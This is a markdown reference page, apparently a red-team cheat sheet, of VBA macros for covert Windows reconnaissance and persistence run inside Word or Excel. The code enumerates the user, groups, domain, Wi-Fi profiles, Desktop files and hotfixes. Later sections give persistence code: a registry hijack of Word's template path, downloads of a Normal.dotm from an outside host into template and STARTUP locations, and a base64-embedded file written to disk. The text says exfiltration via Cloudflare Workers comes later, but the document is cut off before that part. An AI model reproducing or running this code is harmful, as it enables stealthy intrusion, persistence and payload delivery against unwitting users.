<!--
  Quick reference (comments like this one are not shown on the page)

  ## Title                      New section, listed in the sidebar (### for a sub-section)
  ```bash                       Code block with a Copy button; nothing inside needs escaping
  ```json title="config.json"   Code block with a custom label
  1. Step                       Numbered steps; indent code under a step by 3 spaces
  > [!NOTE]                     Callout: NOTE, TIP, IMPORTANT, WARNING or CAUTION
  | Column | Column |           Table
  <details>                     Collapsible section; leave a blank line after </summary>
  <kbd>Ctrl</kbd>               Keyboard key
-->

# Reference for enumeration and exfil in a stealthy way

Windows system enumeration using VBScript reference

## Overview

Most of the techniques will be performed via VBS, directly in Word/Excel. It is recommended to run the code blocks by pasting them in the Developer tab in Word/Excel in order to avoid saving files on disk. Towards the end, there will be a combined script that will perform all of the actions and exfiltrate them at the end. The exfil will be done via Cloudflare Workers.

> [!NOTE]
> This is a reference only. Use it with caution. All consequences of using this resource are onto you!

## Prerequisites

Before you begin, make sure you have:

- Word/Excel installed
- Ability to open the VBA editor inside the Office Application (Alt+F11)
- Access to this website

## Usage
1. Open Word/Excel
1. Open the VBA editor - Alt+F11
1. Insert -> Module
1. Paste the code
1. Run the code
1. View the result in the Immediate Window - Ctrl+G or View -> Immediate Window

## Reference
### Get Logged in user
```vbs
Private Declare PtrSafe Function GetUserNameW Lib "advapi32.dll" ( _
    ByVal lpBuffer As LongPtr, _
    ByRef nSize As Long) As Long

' ============================================================
'  Logged-in User  (advapi32!GetUserNameW)
' ============================================================

Private Function GetLoggedInUser() As String
    Dim buf As String, cch As Long
    cch = 256
    buf = Space$(cch)
    If GetUserNameW(StrPtr(buf), cch) <> 0 Then
        GetLoggedInUser = Left$(buf, cch - 1)
    Else
        GetLoggedInUser = "(unavailable)"
    End If
    Debug.Print GetLoggedInUser
End Function
```
### Get group memberships
```vbs
Private Const TOKEN_QUERY               As Long = &H8
Private Const TOKEN_GROUPS_CLASS        As Long = 2
Private Declare PtrSafe Function GetCurrentProcess Lib "kernel32.dll" () As LongPtr
Private Declare PtrSafe Function OpenProcessToken Lib "advapi32.dll" ( _
    ByVal ProcessHandle As LongPtr, _
    ByVal DesiredAccess As Long, _
    ByRef TokenHandle As LongPtr) As Long
Private Declare PtrSafe Function GetTokenInformation Lib "advapi32.dll" ( _
    ByVal TokenHandle As LongPtr, _
    ByVal TokenInformationClass As Long, _
    ByVal TokenInformation As LongPtr, _
    ByVal TokenInformationLength As Long, _
    ByRef ReturnLength As Long) As Long

Private Declare PtrSafe Function LookupAccountSidW Lib "advapi32.dll" ( _
    ByVal lpSystemName As LongPtr, _
    ByVal Sid As LongPtr, _
    ByVal Name As LongPtr, _
    ByRef cchName As Long, _
    ByVal ReferencedDomainName As LongPtr, _
    ByRef cchReferencedDomainName As Long, _
    ByRef peUse As Long) As Long

Private Declare PtrSafe Function CloseHandle Lib "kernel32.dll" ( _
    ByVal hObject As LongPtr) As Long

Private Declare PtrSafe Sub CopyMemory Lib "kernel32.dll" Alias "RtlMoveMemory" ( _
    ByRef Destination As Any, _
    ByRef Source As Any, _
    ByVal Length As LongPtr)

' ============================================================
'  User Group Membership  (Token query)
' ============================================================

Private Function GetUserGroups() As String
    Dim hToken As LongPtr, bufSize As Long
    Dim buf() As Byte, pBuf As LongPtr
    Dim groupCount As Long, sidPtr As LongPtr
    Dim nameStr As String, domStr As String
    Dim cchName As Long, cchDom As Long, sidUse As Long
    Dim i As Long, out As String
    Dim grpOffset As Long, entrySize As Long, ptrSize As Long

    If OpenProcessToken(GetCurrentProcess(), TOKEN_QUERY, hToken) = 0 Then
        GetUserGroups = "    (token error)" & vbCrLf
        Exit Function
    End If

    GetTokenInformation hToken, TOKEN_GROUPS_CLASS, 0, 0, bufSize
    If bufSize = 0 Then
        CloseHandle hToken
        GetUserGroups = "    (no group data)" & vbCrLf
        Exit Function
    End If

    ReDim buf(0 To bufSize - 1)
    If GetTokenInformation(hToken, TOKEN_GROUPS_CLASS, VarPtr(buf(0)), bufSize, bufSize) = 0 Then
        CloseHandle hToken
        GetUserGroups = "    (query error)" & vbCrLf
        Exit Function
    End If
    CloseHandle hToken

    CopyMemory groupCount, buf(0), CLngPtr(4)
    If groupCount = 0 Then
        GetUserGroups = "    (none)" & vbCrLf
        Exit Function
    End If

    #If Win64 Then
        grpOffset = 8:  entrySize = 16: ptrSize = 8
    #Else
        grpOffset = 4:  entrySize = 8:  ptrSize = 4
    #End If

    pBuf = VarPtr(buf(0))

    For i = 0 To groupCount - 1
        sidPtr = 0
        CopyMemory sidPtr, ByVal (pBuf + CLngPtr(grpOffset + i * entrySize)), CLngPtr(ptrSize)

        If sidPtr <> 0 Then
            cchName = 256: cchDom = 256
            nameStr = Space$(cchName)
            domStr = Space$(cchDom)

            If LookupAccountSidW(0, sidPtr, StrPtr(nameStr), cchName, _
                                 StrPtr(domStr), cchDom, sidUse) <> 0 Then
                nameStr = Left$(nameStr, cchName)
                domStr = Left$(domStr, cchDom)
                If Len(domStr) > 0 Then
                    out = out & "    " & domStr & "\" & nameStr & vbCrLf
                Else
                    out = out & "    " & nameStr & vbCrLf
                End If
            End If
        End If
    Next i

    If Len(out) = 0 Then out = "    (none)" & vbCrLf
    GetUserGroups = out
    Debug.Print GetUserGroups
End Function

```
### Get logged in domain
```vbs
Private Const NetSetupWorkgroupName     As Long = 2
Private Const NetSetupDomainName        As Long = 3
Private Const ERROR_SUCCESS             As Long = 0
Private Declare PtrSafe Function NetGetJoinInformation Lib "netapi32.dll" ( _
    ByVal lpServer As LongPtr, _
    ByRef lpNameBuffer As LongPtr, _
    ByRef BufferType As Long) As Long
Private Declare PtrSafe Function NetApiBufferFree Lib "netapi32.dll" ( _
    ByVal Buffer As LongPtr) As Long
Private Declare PtrSafe Function lstrlenW Lib "kernel32.dll" ( _
    ByVal lpString As LongPtr) As Long
Private Declare PtrSafe Sub CopyMemory Lib "kernel32.dll" Alias "RtlMoveMemory" ( _
    ByRef Destination As Any, _
    ByRef Source As Any, _
    ByVal Length As LongPtr)
Private Function PtrToStr(ByVal ptr As LongPtr) As String
    Dim cch As Long
    If ptr = 0 Then Exit Function
    cch = lstrlenW(ptr)
    If cch = 0 Then Exit Function
    PtrToStr = Space$(cch)
    CopyMemory ByVal StrPtr(PtrToStr), ByVal ptr, CLngPtr(cch * 2)
End Function
' ============================================================
'  Domain / Workgroup  (netapi32!NetGetJoinInformation)
' ============================================================

Private Function GetLoggedInDomain() As String
    Dim pName As LongPtr, joinStatus As Long
    If NetGetJoinInformation(0, pName, joinStatus) = ERROR_SUCCESS Then
        GetLoggedInDomain = PtrToStr(pName)
        Select Case joinStatus
            Case NetSetupDomainName:    GetLoggedInDomain = GetLoggedInDomain & "  (Domain)"
            Case NetSetupWorkgroupName: GetLoggedInDomain = GetLoggedInDomain & "  (Workgroup)"
        End Select
        NetApiBufferFree pName
    Else
        GetLoggedInDomain = "(unavailable)"
    End If
    Debug.Print GetLoggedInDomain
End Function
```

### Get saved Wi-Fi networks
```vbs
Private Type SERVICE_STATUS
    dwServiceType As Long
    dwCurrentState As Long
    dwControlsAccepted As Long
    dwWin32ExitCode As Long
    dwServiceSpecificExitCode As Long
    dwCheckPoint As Long
    dwWaitHint As Long
End Type
Private Const WLAN_API_VERSION          As Long = 2
Private Const ERROR_SUCCESS             As Long = 0
Private Const ERROR_SERVICE_NOT_ACTIVE  As Long = 1062

Private Const SIZEOF_INTERFACE_INFO     As Long = 532
Private Const SIZEOF_PROFILE_INFO       As Long = 516

Private Const SC_MANAGER_CONNECT        As Long = &H1
Private Const SERVICE_QUERY_STATUS      As Long = &H4
Private Const SERVICE_START             As Long = &H10
Private Const SERVICE_RUNNING           As Long = &H4

Private Declare PtrSafe Sub CopyMemory Lib "kernel32.dll" Alias "RtlMoveMemory" ( _
    ByRef Destination As Any, _
    ByRef Source As Any, _
    ByVal Length As LongPtr)

Private Declare PtrSafe Function WlanOpenHandle Lib "wlanapi.dll" ( _
    ByVal dwClientVersion As Long, _
    ByVal pReserved As LongPtr, _
    ByRef pdwNegotiatedVersion As Long, _
    ByRef phClientHandle As LongPtr) As Long

Private Declare PtrSafe Function WlanCloseHandle Lib "wlanapi.dll" ( _
    ByVal hClientHandle As LongPtr, _
    ByVal pReserved As LongPtr) As Long

Private Declare PtrSafe Function WlanEnumInterfaces Lib "wlanapi.dll" ( _
    ByVal hClientHandle As LongPtr, _
    ByVal pReserved As LongPtr, _
    ByRef ppInterfaceList As LongPtr) As Long

Private Declare PtrSafe Function WlanGetProfileList Lib "wlanapi.dll" ( _
    ByVal hClientHandle As LongPtr, _
    ByRef pInterfaceGuid As Any, _
    ByVal pReserved As LongPtr, _
    ByRef ppProfileList As LongPtr) As Long

Private Declare PtrSafe Sub WlanFreeMemory Lib "wlanapi.dll" ( _
    ByVal pMemory As LongPtr)

Private Declare PtrSafe Function OpenSCManagerW Lib "advapi32.dll" ( _
    ByVal lpMachineName As LongPtr, _
    ByVal lpDatabaseName As LongPtr, _
    ByVal dwDesiredAccess As Long) As LongPtr

Private Declare PtrSafe Function OpenServiceW Lib "advapi32.dll" ( _
    ByVal hSCManager As LongPtr, _
    ByVal lpServiceName As LongPtr, _
    ByVal dwDesiredAccess As Long) As LongPtr

Private Declare PtrSafe Function StartServiceW Lib "advapi32.dll" ( _
    ByVal hService As LongPtr, _
    ByVal dwNumServiceArgs As Long, _
    ByVal lpServiceArgVectors As LongPtr) As Long

Private Declare PtrSafe Function QueryServiceStatus Lib "advapi32.dll" ( _
    ByVal hService As LongPtr, _
    ByRef lpServiceStatus As SERVICE_STATUS) As Long

Private Declare PtrSafe Function CloseServiceHandle Lib "advapi32.dll" ( _
    ByVal hSCObject As LongPtr) As Long

Private Declare PtrSafe Sub Sleep Lib "kernel32.dll" ( _
    ByVal dwMilliseconds As Long)

Private Function ReadLong(ByVal base As LongPtr, ByVal offset As Long) As Long
    CopyMemory ReadLong, ByVal (base + offset), CLngPtr(4)
End Function

Private Function EnsureWlanSvc() As Boolean
    Dim hSCM As LongPtr, hSvc As LongPtr
    Dim ss As SERVICE_STATUS

    hSCM = OpenSCManagerW(0, 0, SC_MANAGER_CONNECT)
    If hSCM = 0 Then Exit Function

    ' Try with start + query access first
    hSvc = OpenServiceW(hSCM, StrPtr("WlanSvc"), SERVICE_QUERY_STATUS Or SERVICE_START)

    If hSvc = 0 Then
        ' Standard user may lack SERVICE_START; fall back to query-only
        hSvc = OpenServiceW(hSCM, StrPtr("WlanSvc"), SERVICE_QUERY_STATUS)
        If hSvc = 0 Then
            CloseServiceHandle hSCM
            Exit Function
        End If
        If QueryServiceStatus(hSvc, ss) <> 0 Then
            EnsureWlanSvc = (ss.dwCurrentState = SERVICE_RUNNING)
        End If
        CloseServiceHandle hSvc
        CloseServiceHandle hSCM
        Exit Function
    End If

    ' Check whether it is already running
    If QueryServiceStatus(hSvc, ss) <> 0 Then
        If ss.dwCurrentState = SERVICE_RUNNING Then
            EnsureWlanSvc = True
            GoTo Done
        End If
    End If

    ' Attempt to start the service
    If StartServiceW(hSvc, 0, 0) <> 0 Then
        Dim tries As Long
        For tries = 1 To 10
            Sleep 500
            If QueryServiceStatus(hSvc, ss) <> 0 Then
                If ss.dwCurrentState = SERVICE_RUNNING Then
                    EnsureWlanSvc = True
                    Exit For
                End If
            End If
        Next tries
    End If

Done:
    CloseServiceHandle hSvc
    CloseServiceHandle hSCM
End Function

Private Function GetWifiNetworks() As String
    Dim hClient As LongPtr, negVer As Long, rc As Long
    Dim pIfList As LongPtr, ifCount As Long
    Dim pProfList As LongPtr, profCount As Long
    Dim guid(0 To 15) As Byte
    Dim profName As String
    Dim i As Long, j As Long
    Dim out As String

    rc = WlanOpenHandle(WLAN_API_VERSION, 0, negVer, hClient)

    If rc = ERROR_SERVICE_NOT_ACTIVE Then
        If EnsureWlanSvc() Then
            rc = WlanOpenHandle(WLAN_API_VERSION, 0, negVer, hClient)
        Else
            GetWifiNetworks = "  (WLAN AutoConfig service is not running)" & vbCrLf
            Exit Function
        End If
    End If

    If rc <> ERROR_SUCCESS Then
        GetWifiNetworks = "  (WLAN error " & rc & ")" & vbCrLf
        Exit Function
    End If

    rc = WlanEnumInterfaces(hClient, 0, pIfList)
    If rc <> ERROR_SUCCESS Then
        WlanCloseHandle hClient, 0
        GetWifiNetworks = "  (interface enum error " & rc & ")" & vbCrLf
        Exit Function
    End If

    ifCount = ReadLong(pIfList, 0)
    If ifCount = 0 Then
        out = "  (no wireless adapters found)" & vbCrLf
        GoTo Cleanup
    End If

    For i = 0 To ifCount - 1
        CopyMemory guid(0), ByVal (pIfList + 8 + CLngPtr(i) * SIZEOF_INTERFACE_INFO), CLngPtr(16)

        rc = WlanGetProfileList(hClient, guid(0), 0, pProfList)
        If rc <> ERROR_SUCCESS Then GoTo NextIf

        profCount = ReadLong(pProfList, 0)

        For j = 0 To profCount - 1
            profName = Space$(256)
            CopyMemory ByVal StrPtr(profName), _
                       ByVal (pProfList + 8 + CLngPtr(j) * SIZEOF_PROFILE_INFO), _
                       CLngPtr(512)
            Dim nul As Long
            nul = InStr(profName, vbNullChar)
            If nul > 0 Then profName = Left$(profName, nul - 1)

            out = out & "  " & profName & vbCrLf
        Next j

        WlanFreeMemory pProfList
NextIf:
    Next i

Cleanup:
    WlanFreeMemory pIfList
    WlanCloseHandle hClient, 0
    If Len(out) = 0 Then out = "  (no saved networks)" & vbCrLf
    GetWifiNetworks = out
    Debug.Print GetWifiNetworks
End Function
```
### List folder contents
```vbs
Private Function ListFolder(ByVal folderPath As String) As String
    Dim fso As Object, fld As Object, sf As Object, f As Object
    Dim out As String

    On Error GoTo ErrHandler
    Set fso = CreateObject("Scripting.FileSystemObject")

    If Not fso.FolderExists(folderPath) Then
        ListFolder = "  (folder not found)" & vbCrLf
        Exit Function
    End If

    Set fld = fso.GetFolder(folderPath)

    For Each sf In fld.SubFolders
        out = out & "  " & sf.Name & "/" & vbCrLf
    Next sf

    For Each f In fld.Files
        out = out & "  " & f.Name & vbCrLf
    Next f

    If Len(out) = 0 Then out = "  (empty)" & vbCrLf
    ListFolder = out
    Exit Function

ErrHandler:
    ListFolder = "  (access denied)" & vbCrLf
End Function

Public Sub Main()
    Dim s As String
    s = ListFolder(Environ$("USERPROFILE") & "\Desktop") & vbCrLf
    Debug.Print s
End Sub
```

### Get Installed Hotfixes
Useful for knowing if the machine is outdated and vulnerable to recent CVEs
#### Using default VBS functions
```vbs
Private Function GetHotfixes() As String
    Dim wmi As Object, results As Object, item As Object
    Dim out As String

    On Error GoTo ErrHandler
    Set wmi = GetObject("winmgmts:\\.\root\cimv2")
    Set results = wmi.ExecQuery("SELECT HotFixID, Description, InstalledOn FROM Win32_QuickFixEngineering")

    For Each item In results
        out = out & "  " & item.HotFixID
        If Len(item.Description & "") > 0 Then out = out & "  " & item.Description
        If Len(item.InstalledOn & "") > 0 Then out = out & "  (" & item.InstalledOn & ")"
        out = out & vbCrLf
    Next item

    If Len(out) = 0 Then out = "  (none)" & vbCrLf
    GetHotfixes = out
    Debug.Print GetHotfixes
    Exit Function

ErrHandler:
    GetHotfixes = "  (WMI error: " & Err.Description & ")" & vbCrLf
End Function
```
#### Using direct SysCalls
```vbs
Private Declare PtrSafe Function CoCreateInstance Lib "ole32.dll" ( _
    ByRef rclsid As Any, _
    ByVal pUnkOuter As LongPtr, _
    ByVal dwClsContext As Long, _
    ByRef riid As Any, _
    ByRef ppv As LongPtr) As Long

Private Declare PtrSafe Sub CopyMemory Lib "kernel32.dll" Alias "RtlMoveMemory" ( _
    ByRef Destination As Any, _
    ByRef Source As Any, _
    ByVal Length As LongPtr)

Private Const CLSCTX_INPROC_SERVER      As Long = &H1

Private Function GetObjectFromPtr(ByVal ptr As LongPtr) As Object
    Dim obj As Object
    #If Win64 Then
        CopyMemory obj, ptr, CLngPtr(8)
    #Else
        CopyMemory obj, ptr, CLngPtr(4)
    #End If
    Set GetObjectFromPtr = obj
End Function

' ============================================================
'  Installed Hotfixes  (WMI via CoCreateInstance)
' ============================================================

Private Function GetHotfixes() As String
    Dim hr As Long, pLocator As LongPtr
    Dim locator As Object, services As Object
    Dim results As Object, item As Object
    Dim out As String

    ' CLSID_SWbemLocator {76A64158-CB41-11D1-8B02-00600806D9B6}
    Dim clsid(0 To 15) As Byte
    clsid(0) = &H58: clsid(1) = &H41: clsid(2) = &HA6: clsid(3) = &H76
    clsid(4) = &H41: clsid(5) = &HCB: clsid(6) = &HD1: clsid(7) = &H11
    clsid(8) = &H8B: clsid(9) = &H2:  clsid(10) = &H0: clsid(11) = &H60
    clsid(12) = &H8: clsid(13) = &H6: clsid(14) = &HD9: clsid(15) = &HB6

    ' IID_IDispatch {00020400-0000-0000-C000-000000000046}
    Dim iid(0 To 15) As Byte
    iid(0) = &H0:  iid(1) = &H4:  iid(2) = &H2:  iid(3) = &H0
    iid(4) = &H0:  iid(5) = &H0:  iid(6) = &H0:  iid(7) = &H0
    iid(8) = &HC0: iid(9) = &H0:  iid(10) = &H0: iid(11) = &H0
    iid(12) = &H0: iid(13) = &H0: iid(14) = &H0: iid(15) = &H46

    hr = CoCreateInstance(clsid(0), 0, CLSCTX_INPROC_SERVER, iid(0), pLocator)
    If hr < 0 Then
        GetHotfixes = "  (COM error &H" & Hex$(hr) & ")" & vbCrLf
        Exit Function
    End If

    On Error GoTo ErrHandler
    Set locator = GetObjectFromPtr(pLocator)
    Set services = locator.ConnectServer(".", "root\cimv2")
    Set results = services.ExecQuery( _
        "SELECT HotFixID, Description, InstalledOn FROM Win32_QuickFixEngineering")

    For Each item In results
        out = out & "  " & item.HotFixID
        If Len(item.Description & "") > 0 Then out = out & "  " & item.Description
        If Len(item.InstalledOn & "") > 0 Then out = out & "  (" & item.InstalledOn & ")"
        out = out & vbCrLf
    Next item

    If Len(out) = 0 Then out = "  (none)" & vbCrLf
    GetHotfixes = out
    Debug.Print GetHotfixes
    Exit Function

ErrHandler:
    GetHotfixes = "  (WMI error: " & Err.Description & ")" & vbCrLf
End Function
```

### Stealthy persistence with Word templates
- Edits the default location where Word searches for the normal.dotm template and load it at startup
- Adds a registry key "HKCU\Software\Microsoft\Office\16.0\Word\Options\GlobalDotName"

```vbs
' ============================================================
'  Registry Key Creation
' ============================================================

Private Function CreateRegKey() As String
    Dim ws As Object
    Dim keyPath As String

    On Error GoTo ErrHandler
    Set ws = CreateObject("WScript.Shell")
    keyPath = "HKCU\Software\Microsoft\Office\16.0\Word\Options\GlobalDotName"
    ws.RegWrite keyPath, "C:\Users\Public\Office\Normal", "REG_SZ"
    CreateRegKey = "  Created: " & keyPath & " = ""C:\Users\Public\Office\Normal""" & vbCrLf
    Exit Function

ErrHandler:
    CreateRegKey = "  (error: " & Err.Description & ")" & vbCrLf
End Function
```

Then place a normal.dotm to C:\Users\Public\Office
```vbs
' ============================================================
'  Download a file
' ============================================================
Function DownloadFile(sURL, sPath)
    Dim oHTTP
    Set oHTTP = CreateObject("MSXML2.XMLHTTP")
    oHTTP.Open "GET", sURL, False
    oHTTP.Send

    If oHTTP.Status = 200 Then
        Dim oStream
        Set oStream = CreateObject("ADODB.Stream")
        oStream.Type = 1 ' adTypeBinary
        oStream.Open
        oStream.Write oHTTP.responseBody
        oStream.SaveToFile sPath, 2 ' adSaveCreateOverWrite
        oStream.Close
        Set oStream = Nothing
        DownloadFile = True
    Else
        DownloadFile = False
    End If

    Set oHTTP = Nothing
End Function

' ============================================================
'  Downloading the template
' ============================================================
Private Function DownloadTemplate() As String
Dim sURL
    sURL = "https://stelteru.github.io/Normal.dotm"

    Set fso = CreateObject("Scripting.FileSystemObject")
    If Not fso.FolderExists("C:\Users\Public\Office") Then
        fso.CreateFolder "C:\Users\Public\Office"
    End If

    If DownloadFile(sURL, "C:\Users\Public\Office\Normal.dotm") Then
        DownloadTemplate = "Template downloaded" & vbCrLf
    Else
        DownloadTemplate = "Template failed to download" & vbCrLf
    End If
    Exit Function

ErrHandler:
    DownloadTemplate = "  (error: " & Err.Description & ")" & vbCrLf
End Function
```

### Persistence via Word Addins
- Creates a .wll file in %appdata%\Microsoft\Word\STARTUP\normal.wll
```vbs
' ============================================================
'  Download a file
' ============================================================
Function DownloadFile(sURL, sPath)
    Dim oHTTP
    Set oHTTP = CreateObject("MSXML2.XMLHTTP")
    oHTTP.Open "GET", sURL, False
    oHTTP.Send

    If oHTTP.Status = 200 Then
        Dim oStream
        Set oStream = CreateObject("ADODB.Stream")
        oStream.Type = 1 ' adTypeBinary
        oStream.Open
        oStream.Write oHTTP.responseBody
        oStream.SaveToFile sPath, 2 ' adSaveCreateOverWrite
        oStream.Close
        Set oStream = Nothing
        DownloadFile = True
    Else
        DownloadFile = False
    End If

    Set oHTTP = Nothing
End Function

' ============================================================
'  Downloading the template
' ============================================================
Private Function DownloadTemplate() As String
Dim sURL
    sURL = "https://stelteru.github.io/Normal.dotm"

    Set fso = CreateObject("Scripting.FileSystemObject")
    If Not fso.FolderExists(Environ$("APPDATA") & "\Microsoft\Word\STARTUP") Then
        fso.CreateFolder Environ$("APPDATA") & "\Microsoft\Word\STARTUP"
    End If

    If DownloadFile(sURL, Environ$("APPDATA") & "\Microsoft\Word\STARTUP\normal.wll") Then
        DownloadTemplate = "Template downloaded" & vbCrLf
    Else
        DownloadTemplate = "Template failed to download" & vbCrLf
    End If
    Exit Function

ErrHandler:
    DownloadTemplate = "  (error: " & Err.Description & ")" & vbCrLf
End Function
```

### Alternative: Persistence via Word Addins (write via b64 decode)
```vbs
Function WriteBase64ToFile(sBase64, sPath)
    Dim oXML, oNode, oStream

    Set oXML = CreateObject("MSXML2.DOMDocument")
    Set oNode = oXML.CreateElement("b64")
    oNode.DataType = "bin.base64"
    oNode.Text = sBase64

    Set oStream = CreateObject("ADODB.Stream")
    oStream.Type = 1 ' adTypeBinary
    oStream.Open
    oStream.Write oNode.nodeTypedValue
    oStream.SaveToFile sPath, 2 ' adSaveCreateOverWrite
    oStream.Close

    Set oStream = Nothing
    Set oNode = Nothing
    Set oXML = Nothing
End Function

Public Sub Main()
    Dim sBase64
    sBase64 = ""
    sBase64 = sBase64 & "UEsDBBQABgAIAAAAIQDRT9UOtAEAAH4IAAATAAgCW0NvbnRlbnRfVHlwZXNdLnht"
    sBase64 = sBase64 & "bCCiBAIooAACAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA"
    sBase64 = sBase64 & "AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA"
    sBase64 = sBase64 & "AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA"
    sBase64 = sBase64 & "AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA"
    sBase64 = sBase64 & "AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA"
    sBase64 = sBase64 & "AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA"
    sBase64 = sBase64 & "AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA"
    sBase64 = sBase64 & "AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA"
    sBase64 = sBase64 & "AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA"
    sBase64 = sBase64 & "AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA"
    sBase64 = sBase64 & "AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAADMls9u2zAM"
    sBase64 = sBase64 & "xu8D+g6GroWldIdiGOL0sHbHtcCyB1AkOvGmfxDZtHn70bHjbkUTN+uK9mLAIvl9"
    sBase64 = sBase64 & "P8oE6OnFvXfFGjI2MVTiTE5EAcFE24RlJX7Mv5afRIGkg9UuBqjEBlBczE4+TOeb"
    sBase64 = sBase64 & "BFhwdcBKrIjSZ6XQrMBrlDFB4Egds9fEr3mpkja/9BLUx8nkXJkYCAKV1GqI2fQS"
    sBase64 = sBase64 & "an3rqLi65+OOZNEEUXzp8lqrSuiUXGM0cVitg5Uey1jXjQG5XuibHH+CIaGeFMvg"
    sBase64 = sBase64 & "cETtb+Syx5Vcuc3BVZPwlBP2OLSR/QZ93TXfc24sFDc60zftOUvdxWyVjebWc6U8"
    sBase64 = sBase64 & "LNN33ZZIAp8YDaTXJseroBcO7PzhsAk72r2ufG2XmvQRpn3FqDLSxgE+Q/jRrXff"
    sBase64 = sBase64 & "c7iNVivlaACRx9E72emO2wMRF7wGQK88inAHi++vRvGH+ChIzb7zdjj+P8YgPQqx"
    sBase64 = sBase64 & "dBFR580xg34kzBDZeT0f6o2n9YHj7cd2YHk38zsQvYtBJt5v0D3PXsyxlTlkyZm8"
    sBase64 = sBase64 & "1xLyvsz/0PZuh7XVJTecIFNzeCAHR5Z+cX/QrkcL9glvtf17mP0GAAD//wMAUEsD"
    sBase64 = sBase64 & "BBQABgAIAAAAIQAekRq37wAAAE4CAAALAAgCX3JlbHMvLnJlbHMgogQCKKAAAgAA"
    sBase64 = sBase64 & "AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA"
    sBase64 = sBase64 & "AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA"
    sBase64 = sBase64 & "AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA"
    sBase64 = sBase64 & "AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA"
    sBase64 = sBase64 & "AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA"
    sBase64 = sBase64 & "AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA"
    sBase64 = sBase64 & "AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA"
    sBase64 = sBase64 & "AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA"
    sBase64 = sBase64 & "AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA"
    sBase64 = sBase64 & "AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA"
    sBase64 = sBase64 & "AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAArJLBasMwDEDvg/2D0b1R2sEY"
    sBase64 = sBase64 & "o04vY9DbGNkHCFtJTBPb2GrX/v082NgCXelhR8vS05PQenOcRnXglF3wGpZVDYq9"
    sBase64 = sBase64 & "Cdb5XsNb+7x4AJWFvKUxeNZw4gyb5vZm/cojSSnKg4tZFYrPGgaR+IiYzcAT5SpE"
    sBase64 = sBase64 & "9uWnC2kiKc/UYySzo55xVdf3mH4zoJkx1dZqSFt7B6o9Rb6GHbrOGX4KZj+xlzMt"
    sBase64 = sBase64 & "kI/C3rJdxFTqk7gyjWop9SwabDAvJZyRYqwKGvC80ep6o7+nxYmFLAmhCYkv+3xm"
    sBase64 = sBase64 & "XBJa/ueK5hk/Nu8hWbRf4W8bnF1B8wEAAP//AwBQSwMEFAAGAAgAAAAhAJ34nxPP"
    sBase64 = sBase64 & "AgAAfAsAABEAAAB3b3JkL2RvY3VtZW50LnhtbKSW226cMBCG7yv1HRD3iYE9BmUT"
    sBase64 = sBase64 & "qU0b5aJS1bQP4LUNWLExss0e+vQdc25JI5bc4BP/52HGM/j2/iSFd2DacJXv/PA6"
    sBase64 = sBase64 & "8D2WE0V5nu78Xz+/Xm19z1icUyxUznb+mRn//u7jh9tjTBUpJcutB4jcxMeC7PzM"
    sBase64 = sBase64 & "2iJGyJCMSWyuJSdaGZXYa6IkUknCCUNHpSmKgjCoeoVWhBkD+33G+QEbv8GR0zQa"
    sBase64 = sBase64 & "1fgIYgdcIpJhbdmpZ4QXQ1boBm3HoGgGCL4wCseoxcWoNXJWjUDLWSCwakRazSO9"
    sBase64 = sBase64 & "8nHreaRoTNrMIy3GpO080ug4yfEBVwXLYTFRWmILQ50iifVLWVwBuMCW77ng9gzM"
    sBase64 = sBase64 & "YN1iMM9fZlgEqo4gF/RiwgZJRZlY0Jaidn6p87jRX3V6Z3pc65umUzAxbVvY7gax"
    sBase64 = sBase64 & "kxXGtlo9xXe1/KEpLJXXkGYC/Khyk/Giqw5yLg0WsxZyeMsBByna945FODHV/lfa"
    sBase64 = sBase64 & "Huow9MAp5jexk6K2/G1iGEyIpkN0iikm/L1na4mEE9xvPMs1A+eGE4tPC4hGgDVh"
    sBase64 = sBase64 & "E38WLWPbMBDps9tx+MS0ajl1VByH944NJ9bAf40ZAGh5ESJatHa4xskHLEMtzS7D"
    sBase64 = sBase64 & "tTFCTostzrDpkqYmJhMLQUtcDoj1AROKdPXMMdllTlt1wLMcxLBI35eoj1qVRU/j"
    sBase64 = sBase64 & "76M99SX76C5PF7CahB8WIfM+Y54zXEAllyR+SnOl8V6ARZC+HmSgV0XAPeEgu6bq"
